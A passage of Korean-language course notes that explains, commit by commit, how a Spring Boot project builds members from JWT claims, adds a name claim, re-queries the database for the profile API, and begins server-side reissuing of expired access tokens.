112                                          new Cookie("apiKey", "wrong-api-key"),
113                                          new Cookie("accessToken", actorAccessToken)
114                                  )
...
125          resultActions
126                  .andExpect(handler().handlerType(ApiV1PostController.class))
127                  .andExpect(handler().methodName("write"))
128                  .andExpect(status().isCreated());
129      }
```

- **[7]** `t15`에서 요청에 쿠키를 붙이려고 서블릿의 `Cookie` 클래스를 가져옵니다. 로그인 테스트에서 응답 쿠키를 검사할 때 쓴 것과 같은 클래스입니다.
- **[76~78]** 새 테스트는 번호 순서와 상관없이 첫 번째 글 쓰기 테스트(`t1`) 바로 아래에 들어갑니다. 테스트 메서드는 이름 순서와 관계없이 각각 독립적으로 실행되므로 위치는 읽기 편한 곳을 고른 것입니다.
- **[79~80]** user1을 DB에서 꺼내 68강에서 만든 `memberService.genAccessToken`으로 **진짜 엑세스 토큰**을 만듭니다. 테스트에서 로그인 API를 거치지 않고 토큰을 바로 만들 수 있는 것도 `MemberService`에 이 메서드를 열어 둔 덕분입니다.
- **[85]** 75강에서 정한 `Bearer {apiKey} {accessToken}` 형식입니다. apiKey 자리에는 어느 회원의 것도 아닌 `wrong-api-key`를 넣었습니다.
  - `getActor`에서 apiKey가 비어 있지 않으므로 `401-1`은 통과합니다.
  - 엑세스 토큰이 유효하므로 `payload`가 `null`이 아니고, 토큰의 `id`로 회원을 얻습니다.
  - 회원을 이미 얻었으므로 apiKey로 DB를 찾는 단계(`findByApiKey`, `401-3`)는 실행되지 않습니다.
- **[96~99]** 요청이 `write`에 도달해 201 Created로 끝나는지만 확인합니다. 인증을 통과했다는 것을 보는 테스트이므로 응답 본문은 검사하지 않습니다.
- **[104~114]** `t14`와 같은 상황을 **쿠키**로 보냅니다. `.cookie(...)`에 쿠키 여러 개를 한 번에 넘길 수 있습니다. `Authorization` 헤더가 없으므로 `getActor`는 쿠키 갈래(75강의 [38~39])로 가서 `apiKey`, `accessToken` 쿠키를 읽습니다. 생략한 [115~124]는 `t14`와 같은 요청 본문과 `print()`입니다.

| 경우 | 요청 (`POST /api/v1/posts`) | 응답 |
|---|---|---|
| 틀린 apiKey + 유효한 엑세스 토큰 (헤더) | `Authorization: Bearer wrong-api-key {accessToken}` | 201, 글 작성 |
| 틀린 apiKey + 유효한 엑세스 토큰 (쿠키) | `Cookie: apiKey=wrong-api-key; accessToken={accessToken}` | 201, 글 작성 |

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

## 82강: 엑세스 토큰 인증에서도 아직 `findById`가 쓰인다 (커밋 없음)

75강의 `getActor`는 엑세스 토큰이 유효하면 토큰 안의 `id`를 꺼낸 다음, 그 `id`로 다시 `memberService.findById(id)`를 부릅니다. 코드에도 "임시코드, 추후 DB 조회 없이 회원객체 생성할 예정"이라는 주석이 달려 있었습니다.

| 인증 수단 | 75강 코드에서 실행되는 쿼리 |
|---|---|
| apiKey | `findByApiKey`: apiKey로 회원 SELECT |
| 엑세스 토큰 | `findById`: id로 회원 SELECT |

결국 어떤 수단으로 인증하든 요청마다 회원 SELECT가 한 번씩 일어납니다. 엑세스 토큰은 서명만 확인하면 DB 없이 믿을 수 있는데(63·76강), 그 장점을 버리고 있는 셈입니다. 이 강에서는 이 문제를 짚고, 84강에서 토큰의 정보만으로 `Member` 객체를 직접 만들어 이 `findById`를 없앱니다.

## 83강: 트랜잭션이 중첩되어도 가장 바깥쪽 트랜잭션만 작동한다 (커밋 없음)

`@Transactional`이 붙은 메서드 안에서 다시 `@Transactional`이 붙은 메서드를 부르면 트랜잭션이 겹칩니다. 예를 들어 글 작성 API `write`에는 `@Transactional`이 붙어 있고, 그 안에서 부르는 서비스나 리포지터리 메서드에도 트랜잭션 설정이 있을 수 있습니다. 강의 제목대로, 이렇게 중첩되어도 **실제로 작동하는 것은 가장 바깥쪽 트랜잭션 하나**입니다. 안쪽 메서드는 이미 열려 있는 바깥 트랜잭션에 그대로 참여합니다.

**트랜잭션과 영속성 컨텍스트의 관계**

- **트랜잭션**은 "이 작업을 한 번에 처리하겠다"는 약속입니다. 은행에서 돈을 보내다가 중간에 문제가 생기면 처음 상태로 되돌리는 것과 같습니다.
- **영속성 컨텍스트**는 엔티티를 잠깐 기억해 두는 공간입니다. 자바 객체를 DB와 연결해서 관리해 줍니다.
- 트랜잭션이 시작되면 영속성 컨텍스트도 함께 만들어지고, 트랜잭션이 끝나면(커밋 또는 롤백) 영속성 컨텍스트도 함께 정리됩니다.
- 즉 **트랜잭션이 열려 있는 동안만 영속성 컨텍스트가 살아 있습니다.** 이렇게 해서 DB와 자바 객체의 상태를 안전하게 맞춥니다.

## 84강: JPA를 거치지 않고 엑세스 토큰으로 `Member` 객체를 직접 만들기

82강에서 짚은 `findById`를 없앱니다. 엑세스 토큰의 서명이 맞으면 그 안의 `id`와 `username`은 우리가 발급한 그대로이므로 믿을 수 있습니다(76강). 그렇다면 DB에서 회원을 다시 읽어 올 필요 없이, **토큰에 든 값으로 `Member` 객체를 `new`로 직접 만들면** 됩니다. 이제 엑세스 토큰이 유효한 요청은 인증 과정에서 회원 SELECT가 일어나지 않습니다.

이렇게 만든 `Member`는 DB에서 조회한 엔티티가 아니라 `id`와 `username`만 채워진 객체입니다. 비밀번호, 닉네임, apiKey, 생성일 등은 비어 있습니다. 이 점 때문에 생기는 문제는 85강에서 다룹니다.

커밋은 두 개입니다. 071에서 기능을 구현하고, 072에서 `Member`가 부모 클래스의 `id` 필드를 직접 건드리지 않고 `setId`를 쓰도록 다듬습니다.

### 커밋 071: 엑세스 토큰의 `id`·`username`으로 `Member`를 직접 생성, `findById` 제거 (84강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `getActor`에서 엑세스 토큰이 유효하면 `findById` 대신 `new Member(id, username)`으로 회원 객체를 만듦 |
| `src/main/java/com/back/domain/member/member/entity/Member.java` | `id`와 `username`만 받는 생성자 추가, 쓰이지 않던 `import lombok.Setter` 삭제 |
| `src/main/java/com/back/global/jpa/entity/BaseEntity.java` | `id` 필드를 `private`에서 `protected`로 바꿔 자식 클래스(`Member`)가 직접 값을 넣을 수 있게 함 |

엑세스 토큰으로 인증할 때 DB 조회가 사라집니다. apiKey로 인증하는 경로(`findByApiKey`)는 그대로입니다.

#### 코드 상세 설명

> 줄 번호는 071 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `BaseEntity.java`**

```java
20  public abstract class BaseEntity {
21      @Id
22      @GeneratedValue(strategy = IDENTITY)
23      protected int id;
```

- **[23]** `private`을 `protected`로 바꿨습니다. `private` 필드는 선언한 클래스 안에서만 쓸 수 있어서, `BaseEntity`를 상속한 `Member`라도 `this.id = ...`처럼 값을 넣을 수 없습니다. `protected`는 **자식 클래스에서도 접근할 수 있게** 해 줍니다.
  - 지금까지는 `id`를 직접 넣을 일이 없었습니다. `@GeneratedValue(strategy = IDENTITY)` 때문에 저장할 때 DB가 번호를 매겨 주고, JPA가 그 값을 필드에 채웠기 때문입니다. 이번에는 DB를 거치지 않고 토큰의 `id`를 우리가 직접 넣어야 해서 바꿉니다.
  - `@Getter`가 클래스에 붙어 있으므로 `getId()`는 그대로입니다.

**② `Member.java`**

```java
22      public Member(int id, String username) {
23          this.id = id;
24          this.username = username;
25      }
```

- **[22~25]** 엑세스 토큰에서 꺼낸 두 값만으로 회원 객체를 만드는 생성자입니다. `password`, `nickname`, `apiKey`는 채우지 않으므로 `null`입니다.
  - **[23]** `id`는 `BaseEntity`의 필드입니다. ①에서 `protected`로 바꿨기 때문에 자식 클래스인 `Member`에서 바로 대입할 수 있습니다.
  - 기존 생성자 `Member(String username, String password, String nickname)`과는 매개변수 개수와 타입이 달라서 둘 다 둘 수 있습니다(생성자 오버로딩).
- 이 파일 맨 위의 `import lombok.Setter;`는 클래스 어디에서도 쓰이지 않던 import라 함께 지웠습니다.

**③ `Rq.java`**

```java
47          if (!accessToken.isBlank()) {
48              Map<String, Object> payload = memberService.payload(accessToken);
49
50              if (payload != null) {
51                  int id = (int) payload.get("id");
52                  String username = (String) payload.get("username");
53
54                  member = new Member(id, username);
55              }
56          }
```

- **[51]** 토큰의 `id`를 꺼내는 것은 75강과 같습니다.
- **[52]** `username`도 꺼냅니다. 72강의 `authTokenService.payload`가 돌려주는 `Map`에 `id`와 `username`이 들어 있습니다. `Map<String, Object>`의 값은 `Object` 타입이므로 `(String)`으로 형변환합니다.
- **[54]** 75강의 `memberService.findById(id).orElse(null)`이 `new Member(id, username)`으로 바뀌었습니다. **DB를 보지 않고** 객체를 만듭니다. 주석 "임시코드, 추후 DB 조회 없이 회원객체 생성할 예정"이 말하던 작업이 이것입니다.
  - 서명 검증을 통과한 토큰이므로 이 값을 믿어도 됩니다(63·76강).
  - 대신 이 `Member`는 JPA가 DB에서 읽어 온 엔티티가 아니므로 닉네임 같은 나머지 정보는 비어 있습니다.
- 그 아래의 apiKey 대체 경로(`member == null`일 때 `findByApiKey`)는 바뀌지 않았습니다.

| 경우 | 요청 | 회원을 얻는 방법 |
|---|---|---|
| apiKey만 | `Authorization: Bearer {apiKey}` | `findByApiKey` (DB 조회) |
| apiKey + 유효한 엑세스 토큰 | `Authorization: Bearer {apiKey} {accessToken}` | `new Member(id, username)` (**DB 조회 없음**) |
| apiKey + 만료·위조된 엑세스 토큰 | `Authorization: Bearer {apiKey} {잘못된 토큰}` | `findByApiKey` (DB 조회) |

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

### 커밋 072: `BaseEntity.id`를 다시 `private`으로, `Member`는 `setId` 사용 (84강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/jpa/entity/BaseEntity.java` | `id`를 다시 `private`으로 되돌리고, 대신 `@Setter(PROTECTED)`로 자식 클래스만 쓸 수 있는 `setId` 생성 |
| `src/main/java/com/back/domain/member/member/entity/Member.java` | `this.id = id` 대신 `setId(id)` 호출 |

동작은 071과 같습니다. 071에서 `id` 필드를 `protected`로 열었던 것을 되돌리고, 필드는 감춘 채 **값을 넣는 통로(세터)만** 자식 클래스에 열어 줍니다.

#### 코드 상세 설명

> 줄 번호는 072 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `BaseEntity.java`**

```java
 8  import lombok.Setter;
...
17  import static lombok.AccessLevel.PROTECTED;
...
22  public abstract class BaseEntity {
23      @Id
24      @GeneratedValue(strategy = IDENTITY)
25      @Setter(PROTECTED)
26      private int id;
```

- **[26]** 필드는 다시 `private`입니다. 자식 클래스라도 필드에 직접 대입할 수는 없습니다.
- **[25]** Lombok의 `@Setter`는 필드에 붙이면 그 필드의 세터 `setId(int id)`를 만들어 줍니다. 괄호 안의 `PROTECTED`는 **만들어지는 세터의 접근 제어자**입니다. 그래서 `protected void setId(int id)`가 생기고, `BaseEntity`를 상속한 클래스(그리고 같은 패키지)에서만 부를 수 있습니다. 컨트롤러나 서비스 같은 바깥 코드에서는 `member.setId(...)`를 부를 수 없으므로, 아무나 회원의 `id`를 바꾸지 못합니다.
- **[8], [17]** `@Setter`와 `AccessLevel.PROTECTED`를 쓰기 위한 import입니다. `import static`으로 가져왔기 때문에 `AccessLevel.PROTECTED` 대신 `PROTECTED`라고만 적을 수 있습니다.

**② `Member.java`**

```java
22      public Member(int id, String username) {
23          setId(id);
24          this.username = username;
25      }
```

- **[23]** 부모의 필드에 직접 대입하던 `this.id = id`가 부모가 열어 준 `setId(id)` 호출로 바뀌었습니다. 강의 커밋 설명대로 "`Member` 클래스가 부모의 `id`를 직접 다루지 않고 `setId` 메서드를 사용"하도록 한 것입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

## 85강: 글 작성 응답의 작성자 이름 때문에 다시 `findById`

84강에서 엑세스 토큰으로 만든 `Member`에는 `id`와 `username`만 들어 있습니다. 그런데 글 작성 API는 응답으로 `PostDto`를 돌려주고, `PostDto`에는 `authorName`(작성자 이름)이 있습니다. `authorName`은 `post.getAuthor().getName()`, 즉 회원의 `nickname`에서 오는데, 토큰으로 만든 `Member`는 `nickname`이 `null`입니다. 엑세스 토큰으로 글을 쓰면 응답의 작성자 이름이 비게 됩니다.

이 강에서는 글 작성 API에서만 `rq.getActor()`로 얻은 `id`로 `memberService.findById`를 한 번 더 불러, 이름까지 채워진 진짜 회원 엔티티를 씁니다. 인증 자체는 여전히 DB 없이 하지만, 응답에 필요한 정보 때문에 이 API에서는 회원 SELECT가 다시 생깁니다. 86강에서 이 조회를 없애는 다른 방법을 씁니다.

**쿠키에 엑세스 토큰을 저장한다면 claims를 많이 넣으면 왜 안 좋을까?**

이름이 필요하다면 토큰에 이름까지 넣으면 되지 않을까요? 그러면 토큰이 커진다는 비용이 있습니다.

- JWT의 claims는 토큰 안에 들어가는 여러 정보(예: 이름, 이메일 등)입니다.
- claims가 많아질수록 토큰이 커지고, 주고받는 데이터 양이 늘어납니다.
- 쿠키는 **모든 요청에 자동으로 포함**됩니다(44강). 74강부터 엑세스 토큰을 쿠키에도 담으므로, 토큰이 커지면 모든 요청이 그만큼 무거워집니다.
- 그래서 claims에는 꼭 필요한 정보만 넣는 것이 좋습니다.

### 커밋 073: 글 작성 시 작성자를 `findById`로 다시 조회 (85강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `MemberService`를 주입받고, `write`에서 `rq.getActor()`의 `id`로 `memberService.findById`를 불러 작성자로 사용 |

엑세스 토큰으로 글을 써도 응답의 `authorName`에 작성자 이름이 채워집니다. 다른 API는 바뀌지 않습니다.

#### 코드 상세 설명

> 줄 번호는 073 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
  4  import com.back.domain.member.member.service.MemberService;
...
 29  public class ApiV1PostController {
 30      private final PostService postService;
 31      private final MemberService memberService;
 32      private final Rq rq;
...
 86      @PostMapping
 87      @Transactional
 88      @Operation(summary = "작성")
 89      public RsData<PostDto> write(
 90              @RequestBody @Valid PostWriteReqBody reqBody
 91      ) {
 92          Member actor = memberService.findById(rq.getActor().getId()).get();
 93
 94          Post post = postService.write(actor, reqBody.title, reqBody.content);
 95
 96          return new RsData<>(
 97                  "201-1",
 98                  "%d번 글이 작성되었습니다.".formatted(post.getId()),
 99                  new PostDto(post)
100          );
101      }
```

- **[31]** `MemberService`를 필드로 추가합니다. 클래스에 `@RequiredArgsConstructor`가 붙어 있으므로 `final` 필드를 하나 더 적기만 하면 생성자 주입이 됩니다.
- **[92]** 두 단계로 읽으면 됩니다.
  - `rq.getActor()`: 인증을 하고 회원을 얻습니다. 엑세스 토큰으로 인증했다면 84강의 `new Member(id, username)`이라 이름이 비어 있습니다.
  - `memberService.findById(...getId()).get()`: 그 `id`로 DB에서 **이름까지 채워진 회원 엔티티**를 다시 읽습니다. `getActor`를 통과했다면 존재하는 회원이므로 `Optional`을 `.get()`으로 바로 꺼냅니다.
- **[94~99]** 이 `actor`가 글의 작성자가 되고, `new PostDto(post)`가 `post.getAuthor().getName()`으로 `authorName`을 채웁니다.
- apiKey로 인증한 경우에는 `getActor`가 이미 DB에서 읽은 엔티티를 주는데도 한 번 더 조회하게 됩니다. 85강 제목대로 "작성자 이름을 구하기 위해서" 감수한 조회이며, 86강에서 다시 정리합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

## 86강: JWT에 `name`까지는 넣는 것이 가성비가 좋다

85강에서 claims를 늘리면 토큰이 커진다고 했습니다. 그래도 강의 제목대로 **`name`까지는 넣는 것이 가성비가 좋습니다.** 작성자 이름은 글·댓글 응답처럼 자주 쓰이는 정보이고, 문자열 하나 정도 늘어나는 대신 85강의 `findById` 같은 조회를 없앨 수 있기 때문입니다.

이 강에서는 엑세스 토큰의 payload에 `name`을 추가하고, `Rq.getActor`가 토큰으로 `Member`를 만들 때 이름까지 채웁니다. 그러면 글 작성 API는 85강 이전처럼 `rq.getActor()`만 써도 응답에 작성자 이름이 나옵니다.

커밋은 세 개입니다. 074에서 payload에 `name`이 들어 있는지 검사하는 테스트를 먼저 추가하고, 075에서 `AuthTokenService`를 고쳐 통과시킵니다. 076에서 `Rq.getActor`가 `name`을 쓰도록 하고 글 작성 API를 다시 `rq.getActor()`만 쓰도록 되돌립니다.

**`정보 표현`과 `쿼리 횟수 줄이기`가 부딪히면?**

이번에는 쿼리를 줄이려고 클레임을 늘렸지만, 쿼리를 최대한 줄여야 한다는 강박이 생기지 않도록 주의합니다. 둘이 충돌하면 **무조건 정보 표현을 따릅니다.**

- 클라이언트가 정보를 많이 요구하는데 쿼리가 많아진다는 이유로 거절하는 것은 좋지 않습니다.
- 정보 표현은 클라이언트(프론트엔드 개발자 등)와의 약속입니다.
- 사실 쿼리가 여러 번 실행되는 것은 문제가 되지 않습니다. 각각의 쿼리를 최적화하면 부담이 되지 않습니다.

### 커밋 074: 엑세스 토큰 payload에 `name`이 있는지 검사하는 테스트 추가 (86강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | `t4`가 기대하는 payload에 `"name", memberUser1.getName()` 추가 |

구현보다 테스트를 먼저 고칩니다. 이 시점의 `AuthTokenService.payload`는 `id`와 `username`만 담은 `Map`을 돌려주므로 `name`을 요구하는 `t4`는 실패합니다. 075에서 구현을 고쳐 통과시킵니다.

#### 코드 상세 설명

> 줄 번호는 074 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenServiceTest.java`**

```java
109      @Test
110      @DisplayName("authTokenService.genAccessToken(member); authTokenService.payload(accessToken);")
111      void t4() {
112          Member memberUser1 = memberService.findByUsername("user1").get();
113
114          String accessToken = authTokenService.genAccessToken(memberUser1);
...
120          Map<String, Object> parsedPayload = authTokenService.payload(accessToken);
121
122          assertThat(parsedPayload)
123                  .containsAllEntriesOf(
124                          Map.of(
125                                  "id", memberUser1.getId(),
126                                  "username", memberUser1.getUsername(),
127                                  "name", memberUser1.getName()
128                          )
129                  );
130      }
```

- **[111~120]** 68강에서 만들고 72강에서 `payload` 검사를 더한 테스트입니다. user1로 엑세스 토큰을 만들고(`genAccessToken`), 그 토큰을 다시 풀어(`payload`) 내용을 확인합니다.
- **[122~129]** `containsAllEntriesOf(...)`는 AssertJ의 `Map` 검사로, `parsedPayload`가 괄호 안 `Map`의 **모든 키-값 쌍을 포함하는지** 봅니다. 여기에 **[127]** `"name"` 항목이 추가되었습니다. 즉 "토큰을 풀었을 때 회원의 이름(닉네임)도 나와야 한다"는 요구입니다.

**테스트 결과**: `./gradlew test` 31개 중 1개 실패

- 실패: `AuthTokenServiceTest > authTokenService.genAccessToken(member); authTokenService.payload(accessToken);`

### 커밋 075: `AuthTokenService`가 엑세스 토큰에 `name`을 넣고 꺼냄 (86강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/service/AuthTokenService.java` | `genAccessToken`이 payload에 `name`을 추가하고, `payload`가 돌려주는 `Map`에도 `name`을 담음 |

074에서 고친 `t4`의 요구를 구현합니다. 이제 로그인할 때 발급되는 엑세스 토큰에 회원 이름이 들어갑니다.

#### 코드 상세 설명

> 줄 번호는 075 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenService.java`**

```java
18      String genAccessToken(Member member) {
19          long id = member.getId();
20          String username = member.getUsername();
21          String name = member.getName();
22
23          return Ut.jwt.toString(
24                  secret,
25                  expireSeconds,
26                  Map.of("id", id, "username", username, "name", name)
27          );
28      }
29
30      Map<String, Object> payload(String accessToken) {
31          Map<String, Object> parsedPayload = Ut.jwt.payload(secret, accessToken);
32
33          if (parsedPayload == null) return null;
34
35          int id = (int) parsedPayload.get("id");
36          String username = (String) parsedPayload.get("username");
37          String name = (String) parsedPayload.get("name");
38
39          return Map.of("id", id, "username", username, "name", name);
40      }
```

- **[21]** `Member.getName()`은 `nickname`을 돌려줍니다(18강의 `MemberDto`와 같은 이름 규칙). 토큰에는 `name`이라는 키로 넣습니다.
- **[26]** payload `Map`에 `"name", name` 한 쌍이 추가되었습니다. `Map.of(키1, 값1, 키2, 값2, ...)` 형태이므로 키와 값을 번갈아 적습니다. 이 `Map`이 JWT의 claims가 됩니다(66강의 `Ut.jwt.toString`).
- **[37]** 토큰을 풀 때도 `name`을 꺼냅니다. claims 값은 `Object`로 나오므로 `(String)`으로 형변환합니다.
- **[39]** 돌려주는 `Map`에도 `name`을 넣습니다. 72강에서 본 것처럼 이 메서드는 토큰의 claims를 그대로 넘기지 않고 필요한 키만 골라 새 `Map`을 만들기 때문에, 여기에 추가하지 않으면 토큰 안에 `name`이 있어도 바깥에서는 보이지 않습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

### 커밋 076: `Rq.getActor`가 토큰의 `name`까지 채움, 글 작성은 다시 `rq.getActor()`만 사용 (86강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/entity/Member.java` | 생성자를 `Member(int id, String username, String name)`으로 바꾸고, `nickname`을 채우는 `setName` 추가 |
| `src/main/java/com/back/global/rq/Rq.java` | payload에서 `name`도 꺼내 `new Member(id, username, name)`으로 생성 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | 073에서 넣은 `MemberService` 주입과 `findById`를 되돌려 `rq.getActor()`만 사용 |

엑세스 토큰으로 인증해도 `getActor`가 돌려주는 `Member`에 이름이 들어 있으므로, 글 작성 API는 DB에서 회원을 다시 조회하지 않고도 `authorName`을 채울 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 076 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Member.java`**

```java
18      private String nickname;
...
22      public Member(int id, String username, String name) {
23          setId(id);
24          this.username = username;
25          setName(name);
26      }
...
35      public String getName() {
36          return nickname;
37      }
38
39      public void setName(String name) {
40          this.nickname = name;
41      }
```

- **[22]** 84강의 2개짜리 생성자에 `name`이 추가되었습니다. 이 생성자를 쓰는 곳은 `Rq.getActor` 한 곳뿐이므로 고칠 곳도 거기뿐입니다.
- **[25], [39~41]** 필드 이름은 `nickname`이지만 바깥에서는 `getName()`으로 읽어 왔습니다(18강). 같은 규칙으로 값을 넣는 쪽도 `setName(name)`을 만들어 `nickname`에 저장합니다. 생성자 안에서 `this.nickname = name`이라고 직접 써도 결과는 같지만, 이름 규칙을 `getName`/`setName` 짝으로 맞춘 것입니다.
  - `setName`은 `public`이라 바깥에서도 부를 수 있습니다.

**② `Rq.java`**

```java
50              if (payload != null) {
51                  int id = (int) payload.get("id");
52                  String username = (String) payload.get("username");
53                  String name = (String) payload.get("name");
54
55                  member = new Member(id, username, name);
56              }
```

- **[53]** 075에서 `memberService.payload`(→ `AuthTokenService.payload`)가 `name`도 돌려주게 되었으므로 꺼내서 씁니다.
- **[55]** 이제 토큰으로 만든 `Member`에도 이름이 있습니다. 여전히 DB 조회는 없습니다.

**③ `ApiV1PostController.java`**

```java
28  public class ApiV1PostController {
29      private final PostService postService;
30      private final Rq rq;
...
84      @PostMapping
85      @Transactional
86      @Operation(summary = "작성")
87      public RsData<PostDto> write(
88              @RequestBody @Valid PostWriteReqBody reqBody
89      ) {
90          Member actor = rq.getActor();
```

- **[29~30]** 073에서 추가한 `MemberService` 필드와 import를 다시 지웠습니다.
- **[90]** 073의 `memberService.findById(rq.getActor().getId()).get()`이 84강 이전과 같은 `rq.getActor()`로 돌아왔습니다. 엑세스 토큰으로 인증했다면 이 `actor`는 DB에서 읽은 엔티티가 아니지만, `PostDto`에 필요한 `id`와 이름(`getName()`)은 모두 들어 있습니다.

| 경우 | 요청 (`POST /api/v1/posts`) | `write`에서 회원 SELECT |
|---|---|---|
| apiKey만 | `Authorization: Bearer {apiKey}` | `getActor`의 `findByApiKey` 1번 |
| apiKey + 유효한 엑세스 토큰 | `Authorization: Bearer {apiKey} {accessToken}` | 없음 (073에서는 `findById` 1번) |

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

## 87강: 내 정보 조회처럼 최신성이 중요하면 JWT에 기대지 말고 DB를 조회

엑세스 토큰 안의 정보는 **토큰을 발급한 순간의 값**입니다. 발급 뒤에 회원이 이름을 바꾸더라도 토큰이 만료될 때까지는 옛 이름이 그대로 들어 있습니다. 글 작성 응답의 작성자 이름 정도라면 이 정도 차이는 감수할 수 있지만(86강), **"내 정보 조회"처럼 지금 이 순간의 정확한 정보를 보여 줘야 하는 API**에서는 JWT에 의존하면 안 되고 DB 조회가 필수입니다.

게다가 86강 이후 엑세스 토큰으로 만든 `Member`에는 `id`, `username`, `name`만 있습니다. 내 정보 API가 돌려주는 `MemberDto`에는 `createDate`, `modifyDate`도 들어가는데, 이 값들은 토큰에 없으므로 비게 됩니다. 이 강에서는 내 정보 API에서 `getActor`로 얻은 `id`로 DB에서 회원을 다시 조회합니다.

### 커밋 077: 내 정보 API는 `findById`로 최신 회원 정보 조회 (87강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `me`에서 `rq.getActor()`의 `id`로 `memberService.findById`를 불러 DB의 최신 회원 정보로 응답 |

엑세스 토큰으로 내 정보를 요청해도 `name`, `createDate`, `modifyDate`가 DB의 현재 값으로 채워집니다.

#### 코드 상세 설명

> 줄 번호는 077 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
118      @GetMapping("/me")
119      @Transactional(readOnly = true)
120      public RsData<MemberDto> me() {
121          Member actor = memberService.findById(rq.getActor().getId()).get();
122
123          return new RsData<>(
124                  "200-1",
125                  "%s님의 정보입니다.".formatted(actor.getName()),
126                  new MemberDto(actor)
127          );
128      }
```

- **[121]** 073 커밋(85강)의 글 작성과 같은 모양입니다. `rq.getActor()`로 인증하고, 그 `id`로 DB에서 회원 엔티티를 다시 읽습니다.
  - 이 컨트롤러에는 회원가입·로그인에 쓰던 `MemberService`가 이미 주입되어 있으므로 필드를 추가할 필요는 없습니다.
  - 글 작성과 달리 여기서는 86강 이후에도 이 조회를 되돌리지 않습니다. 87강 제목대로 **최신성이 보장되어야 하는 API**이기 때문입니다.
- **[125~126]** 메시지의 이름과 `MemberDto`의 `id`, `createDate`, `modifyDate`, `name`이 모두 DB에서 읽은 값입니다.
- **[119]** `@Transactional(readOnly = true)`는 그대로입니다. 조회만 하므로 읽기 전용 트랜잭션 안에서 `findById`가 실행됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (31개)

## 88강: 엑세스 토큰이 유효하지 않으면 apiKey로 재발급해 응답에 실어 주기

75강부터 `getActor`는 엑세스 토큰이 만료되었거나 위조되었으면 apiKey로 다시 인증합니다. 요청은 성공하지만, 클라이언트는 여전히 쓸 수 없는 엑세스 토큰을 들고 있으므로 다음 요청부터는 계속 apiKey 경로(DB 조회)를 탑니다. 78강에서 말한 리프레시 토큰의 역할, 즉 **"엑세스 토큰이 만료되면 리프레시 토큰으로 새 엑세스 토큰을 받는다"** 를 아직 하지 않은 것입니다.

이 강에서는 엑세스 토큰이 왔는데 유효하지 않으면, apiKey로 찾은 회원으로 **새 엑세스 토큰을 발급해 응답에 실어 줍니다.** `accessToken` 쿠키를 새 값으로 덮어쓰고, 같은 값을 응답 헤더 `Authorization`에도 넣습니다. 쿠키를 쓰는 브라우저는 자동으로 새 쿠키를 갖게 되고, 헤더로 보내는 클라이언트는 응답 헤더를 읽어 교체하면 됩니다.

**엑세스 토큰 갱신을 누가 하나: 프론트 vs 백**

| 방식 | 어떻게 하나 | 평가 |
|---|---|---|
| 프론트에서 갱신 | 가진 엑세스 토큰으로 요청 → 401이면 apiKey로 "엑세스 토큰 발급" API를 따로 호출 → 받은 토큰을 저장하고 원래 요청을 다시 보냄 | 굉장히 불편합니다. 요청마다 만료에 대비해야 하고 재시도(retry) 로직도 짜야 합니다. |
| 백에서 갱신 v1 (이 강의 방식) | 요청마다 `Authorization: Bearer {apiKey} {accessToken}`을 보냄 → 백이 토큰을 갱신했다면 응답 헤더 `Authorization`에 새 토큰이 실려 옴 → 프론트는 그 값으로 교체 | 매 요청에 두 값을 실어 보내는 것은 살짝 불편하지만, **그 요청이 엑세스 토큰 만료로 실패하지 않는다는 보장**이 있습니다. |

백에서 갱신하는 방식의 프론트 코드는 강의 노트 기준으로 이 정도입니다.

```js
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
    headers: {
        Authorization: `Bearer ${apiKey} ${accessToken}`
    }
});

if (response.headers.has('Authorization')) {
    const accessToken = response.headers.get('Authorization');
    localStorage.setItem("accessToken", accessToken);
}
```

**Postman 설정**

컬렉션의 모든 요청에 Post Response Script를 걸어, 응답 헤더에 새 엑세스 토큰이 있으면 컬렉션 변수 `accessToken`을 갱신합니다. 75강에서 컬렉션의 `Authorization`을 `{{apiKey}} {{accessToken}}`으로 설정했으므로 다음 요청부터 새 토큰이 쓰입니다.

```js
// 응답 헤더에서 Authorization 추출
const accessToken = pm.response.headers.get("Authorization");

// Authorization 헤더가 없으면 종료
if (!accessToken) {
    return;
}

// 컬렉션 변수 저장
pm.collectionVariables.set("accessToken", accessToken);

console.log(`accessToken 교체 : ${accessToken}`);
```

커밋은 두 개입니다. 078에서 재발급을 검사하는 테스트를 먼저 추가하고, 079에서 `Rq.getActor`에 재발급을 구현합니다.

